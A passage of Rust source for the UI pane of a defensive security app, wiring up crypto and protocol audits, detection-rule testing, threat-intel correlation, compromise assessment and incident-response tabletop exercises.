            tabletop_scenario_idx: 0,
            tabletop_scenario_open: false,
            tabletop_session,
            tabletop_selected_choice,
            tabletop_rationale_input: String::new(),
            tabletop_aar: None,
            tabletop_error: None,
        }
    }
}

// ---- Lifecycle & Actions ------------------------------------------------------------------

pub fn opened(app: &mut App, _act: &mut Act) {
    if app.blue_crypto.loaded {
        return;
    }
    app.blue_crypto.loaded = true;
    correlate_cti_action(app, false);
}

fn run_oauth_audit_action(app: &mut App) {
    let raw = app.blue_crypto.oauth_input.clone();
    match serde_json::from_str::<OAuthFlowSample>(&raw) {
        Ok(sample) => {
            let findings = audit_oauth_oidc_flow(&sample);
            let count = findings.len();
            app.blue_crypto.crypto_findings = findings;
            app.blue_crypto.crypto_error = None;
            app.toast(
                if count == 0 {
                    Tone::Success
                } else {
                    Tone::Warning
                },
                format!("OAuth2/OIDC audit complete: {count} finding(s)."),
            );
        }
        Err(err) => {
            let msg = format!("Invalid OAuthFlowSample JSON: {err}");
            app.blue_crypto.crypto_findings.clear();
            app.blue_crypto.crypto_error = Some(msg.clone());
            app.toast(Tone::Danger, msg);
        }
    }
}

fn run_saml_audit_action(app: &mut App) {
    let raw = app.blue_crypto.saml_input.clone();
    match audit_saml_assertion(&raw) {
        Ok(findings) => {
            let count = findings.len();
            app.blue_crypto.crypto_findings = findings;
            app.blue_crypto.crypto_error = None;
            app.toast(
                if count == 0 {
                    Tone::Success
                } else {
                    Tone::Warning
                },
                format!("SAML 2.0 XML audit complete: {count} finding(s)."),
            );
        }
        Err(err) => {
            let msg = format!("SAML audit error: {err}");
            app.blue_crypto.crypto_findings.clear();
            app.blue_crypto.crypto_error = Some(msg.clone());
            app.toast(Tone::Danger, msg);
        }
    }
}

fn run_nonce_audit_action(app: &mut App) {
    let raw = app.blue_crypto.nonce_input.clone();
    match serde_json::from_str::<Vec<NonceSample>>(&raw) {
        Ok(samples) => {
            let findings = detect_nonce_iv_reuse(&samples);
            let count = findings.len();
            app.blue_crypto.crypto_findings = findings;
            app.blue_crypto.crypto_error = None;
            app.toast(
                if count == 0 {
                    Tone::Success
                } else {
                    Tone::Danger
                },
                format!(
                    "Checked {} nonce sample(s): {count} finding(s).",
                    samples.len()
                ),
            );
        }
        Err(err) => {
            let msg = format!("Invalid NonceSample JSON array: {err}");
            app.blue_crypto.crypto_findings.clear();
            app.blue_crypto.crypto_error = Some(msg.clone());
            app.toast(Tone::Danger, msg);
        }
    }
}

fn run_timing_analysis_action(app: &mut App) {
    let base_res = parse_timing_csv(&app.blue_crypto.timing_baseline_input);
    let cand_res = parse_timing_csv(&app.blue_crypto.timing_candidate_input);
    match (base_res, cand_res) {
        (Ok(base), Ok(cand)) => {
            let report = analyze_timing_side_channel(&base, &cand);
            let verdict = TimingVerdict::of(&report);
            if let Some(finding) = report.finding.clone() {
                app.blue_crypto
                    .crypto_findings
                    .retain(|f| f.category != CryptoAuditCategory::TimingSideChannel);
                app.blue_crypto.crypto_findings.insert(0, finding);
            } else {
                app.blue_crypto
                    .crypto_findings
                    .retain(|f| f.category != CryptoAuditCategory::TimingSideChannel);
            }
            app.blue_crypto.timing_report = Some(report);
            app.blue_crypto.crypto_error = None;
            app.toast(verdict.tone, verdict.toast);
        }
        (Err(e), _) | (_, Err(e)) => {
            app.blue_crypto.timing_report = None;
            app.blue_crypto
                .crypto_findings
                .retain(|f| f.category != CryptoAuditCategory::TimingSideChannel);
            app.blue_crypto.crypto_error = Some(e.clone());
            app.toast(Tone::Danger, e);
        }
    }
}

/// What a Welch's t-test report says, for its stat, its tag and its toast. Too few readings or
/// no variance leave t undefined: the test says nothing, which is not "constant-time".
struct TimingVerdict {
    value: String,
    tag: &'static str,
    tone: Tone,
    toast: String,
}

impl TimingVerdict {
    fn of(tr: &TimingAnalysisReport) -> Self {
        let t_abs = tr.welch_t.abs();
        if tr.insufficient_samples {
            let caption = format!("Needs {MIN_TIMING_SAMPLES_PER_CLASS}+ readings in each series");
            return Self {
                value: "Not enough readings".to_string(),
                toast: format!("Welch's t-test inconclusive: {caption}."),
                tag: "Insufficient samples",
                tone: Tone::Warning,
            };
        }
        if tr.zero_variance {
            return Self {
                value: "|t| undefined".to_string(),
                toast: "Welch's t-test inconclusive: both series have zero variance.".to_string(),
                tag: "Zero variance",
                tone: Tone::Warning,
            };
        }
        if tr.significant_leak {
            Self {
                value: format!("|t| {t_abs:.2}"),
                tag: "Timing leak (CWE-208)",
                tone: Tone::Danger,
                toast: format!(
                    "Welch's t-test complete: |t| = {t_abs:.2} (significant timing leak)."
                ),
            }
        } else {
            Self {
                value: format!("|t| {t_abs:.2}"),
                tag: "Constant-time OK",
                tone: Tone::Success,
                toast: format!(
                    "Welch's t-test complete: |t| = {t_abs:.2} (within constant-time threshold)."
                ),
            }
        }
    }
}

fn run_zeroization_audit_action(app: &mut App) {
    let raw = app.blue_crypto.zeroize_input.clone();
    let findings = audit_key_zeroization_source(&raw);
    let count = findings.len();
    app.blue_crypto.crypto_findings = findings;
    app.blue_crypto.crypto_error = None;
    app.toast(
        if count == 0 {
            Tone::Success
        } else {
            Tone::Warning
        },
        format!("Key zeroization audit complete: {count} finding(s)."),
    );
}

fn run_active_crypto_tool_action(app: &mut App) {
    match app.blue_crypto.crypto_tool {
        CryptoTool::OAuthOidc => run_oauth_audit_action(app),
        CryptoTool::SamlXml => run_saml_audit_action(app),
        CryptoTool::NonceAndTiming => {
            run_nonce_audit_action(app);
            let nonce_error = app.blue_crypto.crypto_error.take();
            run_timing_analysis_action(app);
            // A timing run that succeeds must not hide the nonce input's error.
            if nonce_error.is_some() {
                app.blue_crypto.crypto_error = nonce_error;
            }
        }
        CryptoTool::KeyZeroization => run_zeroization_audit_action(app),
    }
}

fn run_kat_vectors_action(app: &mut App) {
    let report = run_crypto_test_vectors();
    let passed = report.passed;
    let total = report.total;
    let ok = report.all_passed;
    app.blue_crypto.kat_report = Some(report);
    app.toast(
        if ok { Tone::Success } else { Tone::Danger },
        format!("NIST/RFC Known-Answer Tests: {passed}/{total} passed."),
    );
}

fn switch_detection_engine_action(app: &mut App, kind: DetectionRuleKind) {
    let (rule, fixtures) = sample_detection_bundle(kind);
    app.blue_crypto.det_kind = kind;
    app.blue_crypto.det_kind_open = false;
    app.blue_crypto.det_rule_input = rule;
    app.blue_crypto.det_fixtures_input = fixtures;
    run_detection_suite_action(app, false);
}

fn run_detection_suite_action(app: &mut App, notify: bool) {
    let rule = DetectionRuleInput {
        kind: app.blue_crypto.det_kind,
        source: app.blue_crypto.det_rule_input.clone(),
    };
    let cases =
        match serde_json::from_str::<Vec<DetectionTestCase>>(&app.blue_crypto.det_fixtures_input) {
            Ok(c) => c,
            Err(err) => {
                let msg = format!("Invalid DetectionTestCase JSON array: {err}");
                app.blue_crypto.det_report = None;
                app.blue_crypto.det_pack = None;
                app.blue_crypto.det_error = Some(msg.clone());
                if notify {
                    app.toast(Tone::Danger, msg);
                }
                return;
            }
        };

    match run_detection_test_suite(&rule, &cases) {
        Ok(report) => {
            let passed = report.passed;
            let tp = report.tp;
            let fp = report.fp;
            let tn = report.tn;
            let fn_count = report.fn_count;
            app.blue_crypto.det_report = Some(report);
            app.blue_crypto.det_error = None;
            match export_detection_rule_pack(&rule) {
                Ok(pack) => app.blue_crypto.det_pack = Some(pack),
                Err(err) => {
                    app.blue_crypto.det_pack = None;
                    app.blue_crypto.det_error = Some(err.to_string());
                }
            }
            if notify {
                app.toast(
                    if passed { Tone::Success } else { Tone::Warning },
                    format!(
                        "Detection suite {}: TP={tp} FP={fp} TN={tn} FN={fn_count}.",
                        if passed { "passed" } else { "failed" }
                    ),
                );
            }
        }
        Err(err) => {
            let msg = err.to_string();
            app.blue_crypto.det_report = None;
            app.blue_crypto.det_pack = None;
            app.blue_crypto.det_error = Some(msg.clone());
            if notify {
                app.toast(Tone::Danger, format!("Detection suite error: {msg}"));
            }
        }
    }
}

fn export_detection_pack_action(app: &mut App) {
    let rule = DetectionRuleInput {
        kind: app.blue_crypto.det_kind,
        source: app.blue_crypto.det_rule_input.clone(),
    };
    match export_detection_rule_pack(&rule) {
        Ok(pack) => {
            let name = pack.rule_name.clone();
            app.blue_crypto.det_pack = Some(pack);
            app.blue_crypto.det_error = None;
            app.toast(
                Tone::Success,
                format!("Exported Git-ready Sigma YAML / KQL / SPL pack for '{name}'."),
            );
        }
        Err(err) => {
            let msg = err.to_string();
            app.blue_crypto.det_pack = None;
            app.blue_crypto.det_error = Some(msg.clone());
            app.toast(Tone::Danger, format!("Rule pack export failed: {msg}"));
        }
    }
}

fn correlate_cti_action(app: &mut App, notify: bool) {
    let kev_raw = app.blue_crypto.kev_input.clone();
    let stix_raw = app.blue_crypto.stix_input.clone();

    let kev = match parse_kev_catalog(&kev_raw) {
        Ok(entries) => entries,
        Err(err) => {
            let msg = format!("KEV parse error: {err}");
            app.blue_crypto.clear_cti();
            app.blue_crypto.cti_error = Some(msg.clone());
            if notify {
                app.toast(Tone::Danger, msg);
            }
            return;
        }
    };
    let stix = match parse_stix_bundle(&stix_raw) {
        Ok(summary) => summary,
        Err(err) => {
            let msg = format!("STIX 2.1 parse error: {err}");
            app.blue_crypto.clear_cti();
            app.blue_crypto.cti_error = Some(msg.clone());
            if notify {
                app.toast(Tone::Danger, msg);
            }
            return;
        }
    };

    let (mut graph, mut findings) = if let Some(host) = app.host.as_ref() {
        let g = host.store.load_asset_graph().unwrap_or_default();
        let f = host.store.list_findings().unwrap_or_default();
        (g, f)
    } else {
        (AssetGraph::new(), Vec::new())
    };

    let ws_assets = graph.node_count();
    let ws_findings = findings.len();
    if app.blue_crypto.cti_include_sample_target {
        augment_with_sample_cti_target(&mut graph, &mut findings);
    }

    let report = correlate_cti_with_assets(&graph, &findings, &kev, &stix);
    let kev_hits = report.kev_hit_count;
    let ioc_hits = report.stix_ioc_hit_count;
    let kev_len = kev.len();
    let stix_iocs = stix.iocs.len();

    app.blue_crypto.kev_entries = kev;
    app.blue_crypto.stix_summary = Some(stix);
    app.blue_crypto.workspace_asset_count = ws_assets;
    app.blue_crypto.workspace_finding_count = ws_findings;
    app.blue_crypto.cti_report = Some(report);
    app.blue_crypto.cti_error = None;

    if notify {
        app.toast(
            Tone::Success,
            format!(
                "Parsed {kev_len} KEV(s) & {stix_iocs} STIX IOC(s); correlated {kev_hits} KEV hit(s), {ioc_hits} IOC hit(s)."
            ),
        );
    }
}

fn switch_audit_source_action(app: &mut App, source: AuditLogSource) {
    app.blue_crypto.audit_source = source;
    app.blue_crypto.audit_source_open = false;
    app.blue_crypto.audit_input = sample_audit_log(source);
    run_audit_assessment_action(app, true);
}

fn run_audit_assessment_action(app: &mut App, notify: bool) {
    let source = app.blue_crypto.audit_source;
    let raw = app.blue_crypto.audit_input.clone();
    match ingest_audit_timeline(source, &raw) {
        Ok(timeline) => {
            let report = run_compromise_assessment(&timeline);
            let finding_count = report.findings.len();
            let risk = report.risk_score;
            app.blue_crypto.audit_timeline = Some(timeline);
            app.blue_crypto.audit_report = Some(report);
            app.blue_crypto.audit_error = None;
            if notify {
                app.toast(
                    if finding_count > 0 {
                        Tone::Warning
                    } else {
                        Tone::Success
                    },
                    format!(
                        "Compromise assessment ({source}): {finding_count} finding(s), risk {risk}/100."
                    ),
                );
            }
        }
        Err(err) => {
            let msg = format!("Audit log ingest failed: {err}");
            app.blue_crypto.audit_timeline = None;
            app.blue_crypto.audit_report = None;
            app.blue_crypto.audit_error = Some(msg.clone());
            if notify {
                app.toast(Tone::Danger, msg);
            }
        }
    }
}

fn run_purple_mttd_action(app: &mut App, notify: bool) {
    let raw = app.blue_crypto.purple_input.clone();
    match serde_json::from_str::<Vec<PurpleSimulationEvent>>(&raw) {
        Ok(sims) => {
            let report = compute_purple_mttd(&sims);
            let rate_pct = report.detection_rate * 100.0;
            let blind = report.blind_spots.len();
            app.blue_crypto.purple_report = Some(report);
            app.blue_crypto.purple_error = None;
            if notify {
                app.toast(
                    if blind > 0 {
                        Tone::Warning
                    } else {
                        Tone::Success
                    },
                    format!("Purple MTTD: {rate_pct:.0}% detected, {blind} blind spot(s)."),
                );
            }
        }
        Err(err) => {
            let msg = format!("Invalid PurpleSimulationEvent JSON array: {err}");
            app.blue_crypto.purple_report = None;
            app.blue_crypto.purple_error = Some(msg.clone());
            if notify {
                app.toast(Tone::Danger, msg);
            }
        }
    }
}

fn start_tabletop_scenario_action(app: &mut App, scenario_idx: usize, notify: bool) {
    let Some(scenario) = app
        .blue_crypto
        .tabletop_scenarios
        .get(scenario_idx)
        .cloned()
    else {
        return;
    };
    match TabletopSession::start(&scenario.id) {
        Ok(session) => {
            let first_choice = session
                .current_inject()
                .and_then(|inj| inj.choices.first())
                .map(|c| c.id.clone());
            app.blue_crypto.tabletop_scenario_idx = scenario_idx;
            app.blue_crypto.tabletop_scenario_open = false;
            app.blue_crypto.tabletop_session = Some(session);
            app.blue_crypto.tabletop_selected_choice = first_choice;
            app.blue_crypto.tabletop_rationale_input.clear();
            app.blue_crypto.tabletop_aar = None;
            app.blue_crypto.tabletop_error = None;
            if notify {
                app.toast(
                    Tone::Success,
                    format!("Started tabletop scenario: {}.", scenario.title),
                );
            }
        }
        Err(err) => {
            let msg = err.to_string();
            app.blue_crypto.tabletop_error = Some(msg.clone());
            if notify {
                app.toast(Tone::Danger, msg);
            }
        }
    }
}

fn advance_tabletop_action(app: &mut App) {
    let Some(choice_id) = app.blue_crypto.tabletop_selected_choice.clone() else {
        app.toast(Tone::Warning, "Select a response choice before advancing.");
        return;
    };
    let rationale = app.blue_crypto.tabletop_rationale_input.clone();
    let Some(session) = app.blue_crypto.tabletop_session.as_mut() else {
        app.toast(Tone::Warning, "Start a tabletop scenario first.");
        return;
    };
    match session.advance(&choice_id, &rationale) {
        Ok(eval) => {
            let earned = eval.earned_points;
            let max = eval.max_points;
            let next_choice = session
                .current_inject()
                .and_then(|inj| inj.choices.first())
                .map(|c| c.id.clone());
            let completed = session.is_complete();
            app.blue_crypto.tabletop_selected_choice = next_choice;
            app.blue_crypto.tabletop_rationale_input.clear();
            app.blue_crypto.tabletop_error = None;
            app.toast(
                Tone::Success,
                if completed {
                    format!("Recorded final decision ({earned}/{max} pts). Ready to finalize AAR.")
                } else {
                    format!("Inject scored {earned}/{max} pts; advanced to next inject.")
                },
            );
        }
        Err(err) => {
            let msg = err.to_string();
            app.blue_crypto.tabletop_error = Some(msg.clone());
            app.toast(Tone::Danger, format!("Tabletop advance error: {msg}"));
        }
    }
}

fn finalize_tabletop_action(app: &mut App) {
    let Some(session) = app.blue_crypto.tabletop_session.as_ref() else {
        return;
    };
    match session.finalize() {
        Ok(aar) => {
            let score = aar.score;
            let grade = aar.grade;
            app.blue_crypto.tabletop_aar = Some(aar);
            app.blue_crypto.tabletop_error = None;
            app.toast(
                Tone::Success,
                format!("Finalized NIST SP 800-61r3 AAR: {score}/100 ({grade})."),
            );
        }
        Err(err) => {
            let msg = err.to_string();
            app.blue_crypto.tabletop_error = Some(msg.clone());
            app.toast(Tone::Warning, msg);
        }
    }
}

// ---- UTF-8 Safe Formatting & Visual Helpers -----------------------------------------------

fn truncate_chars(s: &str, max_chars: usize) -> String {
    let mut out: String = s.chars().take(max_chars).collect();
    if s.chars().count() > max_chars {
        out.push('…');
    }
    out
}

fn crypto_severity_tone(sev: CryptoAuditSeverity) -> Tone {
    match sev {
        CryptoAuditSeverity::Critical | CryptoAuditSeverity::High => Tone::Danger,
        CryptoAuditSeverity::Medium => Tone::Warning,
        CryptoAuditSeverity::Low | CryptoAuditSeverity::Info => Tone::Neutral,
    }
}

fn crypto_severity_label(sev: CryptoAuditSeverity) -> &'static str {
    match sev {
        CryptoAuditSeverity::Critical => "Critical",
        CryptoAuditSeverity::High => "High",
        CryptoAuditSeverity::Medium => "Medium",
        CryptoAuditSeverity::Low => "Low",
        CryptoAuditSeverity::Info => "Info",
    }
}

fn crypto_category_label(cat: CryptoAuditCategory) -> &'static str {
    match cat {
        CryptoAuditCategory::OAuthOidc => "OAuth and OIDC",
        CryptoAuditCategory::Saml => "SAML",
        CryptoAuditCategory::NonceIvReuse => "Nonce and IV",
        CryptoAuditCategory::TimingSideChannel => "Timing",
        CryptoAuditCategory::KeyZeroization => "Zeroization",
        CryptoAuditCategory::TestVector => "Known-answer test",
    }
}

fn forensic_severity_tone(sev: ForensicSeverity) -> Tone {
    match sev {
        ForensicSeverity::Critical | ForensicSeverity::High => Tone::Danger,
        ForensicSeverity::Medium => Tone::Warning,
        ForensicSeverity::Low => Tone::Neutral,
    }
}

fn forensic_severity_label(sev: ForensicSeverity) -> &'static str {
    match sev {
        ForensicSeverity::Critical => "Critical",
        ForensicSeverity::High => "High",
        ForensicSeverity::Medium => "Medium",
        ForensicSeverity::Low => "Low",
    }
}

/// A lowercase word the product stores (`"advanced"`), as a sentence-case label (`"Advanced"`).
fn sentence_case(word: &str) -> String {
    let mut chars = word.chars();
    chars.next().map_or_else(String::new, |first| {
        first.to_uppercase().chain(chars).collect()
    })
}

// ---- Main View ----------------------------------------------------------------------------

/// The header's sub-tabs (`panes::subtabs`).
pub fn subtabs(app: &App) -> Vec<super::SubTab> {
    super::sections("blue-crypto-tabs", TAB_LABELS, app.blue_crypto.tab.index())
}

/// The header's sub-tab at `index` was chosen.
pub fn select_section(app: &mut App, index: usize) {
    app.blue_crypto.tab = BlueCryptoTab::from_index(index);
}

/// The island header's actions (`panes::header_actions`): every section is a tool whose run
/// sits on its input's bar, so the header has none.
pub fn header_actions(_app: &App, _cx: &Cx) -> Vec<El<App>> {
    Vec::new()
}

pub fn view(app: &App, cx: &Cx) -> El<App> {
    let width = app.pane_width(cx, Pane::BlueCrypto);
    let body = match app.blue_crypto.tab {
        BlueCryptoTab::CryptoAudit => view_crypto_tab(app, cx, width),
        BlueCryptoTab::DetectionRunner => view_detection_tab(app, cx, width),
        BlueCryptoTab::CtiForensics => view_cti_forensics_tab(app, cx, width),
        BlueCryptoTab::IrTabletop => view_tabletop_tab(app, cx, width),
    };
    col().key("blue-crypto-root").w_full().h_full().child(body)
}

/// This pane's tool split, bound to its models.
fn tool(app: &App, cx: &Cx, key: &str, width: f32, input: El<App>, result: El<App>) -> El<App> {
    let h = app.below_toolbar(cx, Pane::BlueCrypto);
    app.blue_crypto
        .splits
        .build(cx, key, (width, h), input, result, |s| {
            &mut s.blue_crypto.splits
        })
}

/// The primary Run button on a tool's input bar, as a toolbar item.
fn run_item(cx: &Cx, key: &str, label: &str, f: impl Fn(&mut App) + 'static) -> Item {
    let t = cx.theme();
    Item::new(
        ui::button(cx, key, label, Kind::Primary)
            .icon(Builtin::Play)
            .on_press(move |s: &mut App, _| f(s))
            .build(cx),
        ui::control_w(t, label, true),
    )
}

/// A select on a tool's input bar, as a toolbar item.
fn select_item(cx: &Cx, select: El<App>, options: &[&str], max: f32) -> Item {
    Item::new(select, select_w(cx.theme(), options, max))
}

/// An editor region under its header: the header names it, the well fills the rest.
fn editor_region(cx: &Cx, key: &str, title: &str, editor: CodeEditor<App>) -> El<App> {
    col()
        .w_full()
        .grow(1.0)
        .h(0.0)
        .child(ui::section_header(
            cx,
            &format!("{key}-head"),
            title,
            std::iter::empty::<El<App>>(),
        ))
        .child(ui::code_editor(cx, key, editor))
}

// ---- Tab 1: Crypto & Protocols (W16) ------------------------------------------------------

/// What each verifier's two samples are called in the input bar's More menu.
fn sample_labels(tool: CryptoTool) -> [&'static str; 2] {
    match tool {
        CryptoTool::OAuthOidc => ["Load vulnerable flow", "Load hardened flow (RFC 9700)"],
        CryptoTool::SamlXml => ["Load XSW and SHA-1 sample", "Load signed hardened sample"],
        CryptoTool::NonceAndTiming => ["Load leaky timings", "Load constant-time timings"],
        CryptoTool::KeyZeroization => ["Load unwiped key sample", "Load zeroizing guard sample"],
    }
}

fn load_crypto_sample(app: &mut App, hardened: bool) {
    let st = &mut app.blue_crypto;
    match st.crypto_tool {
        CryptoTool::OAuthOidc => st.oauth_input = sample_oauth_flow_json(hardened),
        CryptoTool::SamlXml => st.saml_input = sample_saml_xml(hardened),
        CryptoTool::NonceAndTiming => {
            let (b, c) = sample_timing_series(!hardened);
            st.timing_baseline_input = b;
            st.timing_candidate_input = c;
        }
        CryptoTool::KeyZeroization => st.zeroize_input = sample_zeroization_source(hardened),
    }
    run_active_crypto_tool_action(app);
}

fn view_crypto_tab(app: &App, cx: &Cx, width: f32) -> El<App> {
    let t = cx.theme();
    let st = &app.blue_crypto;
    let [vulnerable, hardened] = sample_labels(st.crypto_tool);

    let tool_select = ui::select("blue-crypto-tool-select", "Verifier")
        .options(CRYPTO_TOOL_LABELS)
        .selected(Some(st.crypto_tool.index()))
        .open(st.crypto_tool_open)
        .on_open(|s, open| s.blue_crypto.crypto_tool_open = open)
        .on_choose(|s, idx| {
            s.blue_crypto.crypto_tool = CryptoTool::from_index(idx);
            s.blue_crypto.finding_sel = 0;
            run_active_crypto_tool_action(s);
        });
    let bar = ui::toolbar("blue-crypto-input-bar", st.splits.input_w(width))
        .start(select_item(
            cx,
            tool_select.max_w(220.0).build(cx),
            &CRYPTO_TOOL_LABELS,
            220.0,
        ))
        .end(run_item(
            cx,
            "blue-crypto-run-audit",
            "Run",
            run_active_crypto_tool_action,
        ))
        .more(MenuOption::new(vulnerable).on_press(|s: &mut App, _| load_crypto_sample(s, false)))
        .more(MenuOption::new(hardened).on_press(|s: &mut App, _| load_crypto_sample(s, true)))
        .build(app, cx);

    let editor = match st.crypto_tool {
        CryptoTool::OAuthOidc => CodeEditor::new(
            "blue-crypto-oauth-input",
            "OAuth 2 and OIDC flow JSON",
            st.oauth_input.as_str(),
        )
        .language("json")
        .on_change(|s: &mut App, _, v| s.blue_crypto.oauth_input = v),
        CryptoTool::SamlXml => CodeEditor::new(
            "blue-crypto-saml-input",
            "SAML 2.0 assertion XML",
            st.saml_input.as_str(),
        )
        .language("xml")
        .on_change(|s: &mut App, _, v| s.blue_crypto.saml_input = v),
        CryptoTool::NonceAndTiming => CodeEditor::new(
            "blue-crypto-nonce-input",
            "Nonce samples JSON",
            st.nonce_input.as_str(),
        )
        .language("json")
        .on_change(|s: &mut App, _, v| s.blue_crypto.nonce_input = v),
        CryptoTool::KeyZeroization => CodeEditor::new(
            "blue-crypto-zeroize-input",
            "Key handling source",
            st.zeroize_input.as_str(),
        )
        .language("rust")
        .on_change(|s: &mut App, _, v| s.blue_crypto.zeroize_input = v),
    };

    let mut options = Vec::new();
    if st.crypto_tool == CryptoTool::NonceAndTiming {
        options.push(option_row(
            cx,
            "blue-crypto-timing-baseline-row",
            "Baseline ns",
            ui::field(
                cx,
                "blue-crypto-timing-baseline",
                "Baseline timings in ns, comma-separated",
                st.timing_baseline_input.clone(),
            )
            .placeholder("Comma-separated readings")
            .on_change(|s: &mut App, a, v| {
                s.blue_crypto.timing_baseline_input = v;
                // Only an action reads the text: the view has nothing to redraw.
                a.view_unchanged();
            })
            .build(cx),
        ));
        options.push(option_row(
            cx,
            "blue-crypto-timing-candidate-row",
            "Candidate ns",
            ui::field(
                cx,
                "blue-crypto-timing-candidate",
                "Candidate timings in ns, comma-separated",
                st.timing_candidate_input.clone(),
            )
            .placeholder("Comma-separated readings")
            .on_change(|s: &mut App, a, v| {
                s.blue_crypto.timing_candidate_input = v;
                // Only an action reads the text: the view has nothing to redraw.
                a.view_unchanged();
            })
            .build(cx),
        ));
    }
    options.push(ui::code_editor(cx, "blue-crypto-audit-editor", editor));
    let input = region("blue-crypto-audit-left", t, bar, options);

    let result = col()
        .key("blue-crypto-audit-right")
        .w_full()
        .h_full()
        .child(ui::section_header(
            cx,
            "blue-crypto-audit-report-head",
            "Findings",
            std::iter::empty::<El<App>>(),
        ))
        .child(crypto_report(app, cx, st.splits.result_w(width)));

    tool(app, cx, "blue-crypto-audit-body", width, input, result)
}

/// The crypto verifier's result: the figures, the findings and the chosen one's account, the
/// t-test's figures, and the known-answer tests.
fn crypto_report(app: &App, cx: &Cx, width: f32) -> El<App> {
    let ink = grid::Ink::of(cx.theme());
    let st = &app.blue_crypto;
    let mut scroll = result_scroll(cx, "blue-crypto-audit-report-scroll");

    if let Some(err) = &st.crypto_error {
        scroll = scroll.child(ui::tool::failed(
            cx,
            "blue-crypto-audit-error",
            err,
            |s: &mut App, _| run_active_crypto_tool_action(s),
        ));
    }

    let findings_tone = if st.crypto_findings.is_empty() {
        Tone::Success
    } else if st.crypto_findings.iter().any(|f| {
        matches!(
            f.severity,
            CryptoAuditSeverity::Critical | CryptoAuditSeverity::High
        )
    }) {
        Tone::Danger
    } else {
        Tone::Warning
    };
    let mut figures = vec![(
        "Findings",
        st.crypto_findings.len().to_string(),
        findings_tone,
    )];
    if st.crypto_tool == CryptoTool::NonceAndTiming
        && let Some(tr) = &st.timing_report
    {
        let v = TimingVerdict::of(tr);
        figures.push(("Welch's t", v.value, v.tone));
    }
    if let Some(kat) = &st.kat_report {
        figures.push((
            "Known-answer tests",
            format!("{} of {} passed", kat.passed, kat.total),
            if kat.all_passed {
                Tone::Success
            } else {
                Tone::Danger
            },
        ));
    }
    scroll = scroll.child(summary(cx, "blue-crypto-metrics", figures));

    if st.crypto_findings.is_empty() {
        scroll = scroll.child(note(
            cx,
            "blue-crypto-findings-empty",
            "No findings: the input passes every check this verifier runs.",
            None,
        ));
    } else {
        let sel = st.finding_sel.min(st.crypto_findings.len() - 1);
        let lines = st
            .crypto_findings
            .iter()
            .enumerate()
            .map(|(idx, f)| {
                grid::Line::new(
                    format!("blue-crypto-finding-{idx}"),
                    vec![
                        grid::words(
                            &ink,
                            crypto_severity_label(f.severity),
                            tone_ink(cx.theme(), crypto_severity_tone(f.severity)),
                        ),
                        grid::mono(&ink, f.cwe.as_str(), ink.body),
                        grid::words(&ink, crypto_category_label(f.category), ink.body),
                        grid::words(&ink, f.title.as_str(), ink.body),
                        grid::mono(&ink, f.location.as_deref().unwrap_or(""), ink.body),
                    ],
                )
                .chosen(idx == sel, move |s: &mut App| {
                    s.blue_crypto.finding_sel = idx
                })
            })
            .collect();
        scroll = scroll.child(
            grid::Table::new(
                &grid::Ink::of(cx.theme()),
                &[
                    grid::Col::text("Severity", 96.0),
                    grid::Col::text("CWE", 96.0).drops(1),
                    grid::Col::text("Category", 120.0).drops(3),
                    grid::Col::fill("Finding", 160.0),
                    grid::Col::text("Location", 160.0).drops(2),
                ],
            )
            .fit(width)
            .block("blue-crypto-findings", lines),
        );
        if let Some(f) = st.crypto_findings.get(sel) {
            scroll = scroll.child(detail(
                cx,
                "blue-crypto-finding-detail",
                &f.title,
                &[("", &f.detail), ("Remediation", &f.remediation)],
            ));
        }
    }

    if st.crypto_tool == CryptoTool::NonceAndTiming
        && let Some(tr) = &st.timing_report
    {
        let v = TimingVerdict::of(tr);
        scroll = scroll
            .child(ui::section_header(
                cx,
                "blue-crypto-timing-head",
                "Welch's t-test",
                [ui::tag(cx, v.tag, v.tone)],
            ))
            .child(
                grid::Table::new(
                    &grid::Ink::of(cx.theme()),
                    &[
                        grid::Col::fill("Series", 160.0),
                        grid::Col::num("Readings", 96.0),
                        grid::Col::num("Mean ns", 120.0),
                    ],
                )
                .fit(width)
                .block(
                    "blue-crypto-timing-report",
                    vec![
                        grid::Line::new(
                            "blue-crypto-timing-baseline-line",
                            vec![
                                grid::words(&ink, "Baseline", ink.body),
                                grid::figure(&ink, tr.baseline_count.to_string()),
                                grid::figure(&ink, format!("{:.1}", tr.baseline_mean_ns)),
                            ],
                        ),
                        grid::Line::new(
                            "blue-crypto-timing-candidate-line",
                            vec![
                                grid::words(&ink, "Candidate", ink.body),
                                grid::figure(&ink, tr.candidate_count.to_string()),
                                grid::figure(&ink, format!("{:.1}", tr.candidate_mean_ns)),
                            ],
                        ),
                    ],
                ),
            )
            .child(summary(
                cx,
                "blue-crypto-timing-figures",
                [
                    (
                        "Difference",
                        format!("{:+.1} ns", tr.mean_diff_ns),
                        Tone::Neutral,
                    ),
                    ("t", format!("{:.3}", tr.welch_t), v.tone),
                    (
                        "Degrees of freedom",
                        format!("{:.1}", tr.degrees_of_freedom),
                        Tone::Neutral,
                    ),
                    ("Threshold", format!("{:.1}", tr.threshold), Tone::Neutral),
                ],
            ));
    }

    let rerun = ui::button(cx, "blue-crypto-run-kat", "Run again", Kind::Quiet)
        .icon(Builtin::Refresh)
        .on_press(|s: &mut App, _| run_kat_vectors_action(s))
        .build(cx);
    scroll = scroll.child(ui::section_header(
        cx,
        "blue-crypto-kat-head",
        "Known-answer tests",
        [rerun],
    ));
    match &st.kat_report {
        Some(kat) => {
            let lines = kat
                .results
                .iter()
                .enumerate()
                .map(|(idx, v)| {
                    grid::Line::new(
                        format!("blue-crypto-kat-row-{idx}"),
                        vec![
                            grid::words(
                                &ink,
                                if v.passed { "Pass" } else { "Fail" },
                                tone_ink(
                                    cx.theme(),
                                    if v.passed {
                                        Tone::Success
                                    } else {
                                        Tone::Danger
                                    },
                                ),
                            ),
                            grid::words(&ink, v.algorithm.as_str(), ink.body),
                            grid::words(&ink, v.standard.as_str(), ink.body),
                            grid::words(&ink, v.detail.as_str(), ink.body),
                        ],
                    )
                })
                .collect();
            scroll = scroll.child(
                grid::Table::new(
                    &grid::Ink::of(cx.theme()),
                    &[
                        grid::Col::text("Result", 80.0),
                        grid::Col::text("Algorithm", 120.0),
                        grid::Col::text("Standard", 140.0).drops(1),
                        grid::Col::fill("Vector", 160.0),
                    ],
                )
                .fit(width)
                .block("blue-crypto-kat-panel", lines),
            );
        }
        None => {
            scroll = scroll.child(note(
                cx,
                "blue-crypto-kat-empty",
                "The NIST and RFC vectors have not run yet.",
                None,
            ));
        }
    }
    scroll
}

// ---- Tab 2: Detection-as-Code (W17) -------------------------------------------------------

fn view_detection_tab(app: &App, cx: &Cx, width: f32) -> El<App> {
